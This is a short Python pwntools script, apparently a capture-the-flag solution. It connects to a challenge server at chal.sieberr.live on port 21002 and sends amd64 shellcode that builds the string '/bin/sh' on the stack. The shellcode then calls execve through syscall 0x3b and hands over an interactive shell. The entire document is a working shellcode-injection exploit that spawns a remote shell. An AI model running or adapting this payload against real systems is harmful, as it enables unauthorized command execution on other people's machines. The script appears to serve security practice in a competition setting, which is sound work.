from pwn import *

context.arch='amd64'

# HOST, PORT = '0.0.0.0', 31337
HOST, PORT = 'chal.sieberr.live', 21002
r = remote(HOST, PORT)

sh = asm(
'''
mov rax, 0x68732f6e69622f
push rax
mov rdi, rsp
xor rax, rax
xor rsi, rsi
mov rax, 0x3b
xor rdx, rdx
syscall
''')
r.sendline(sh)

r.interactive()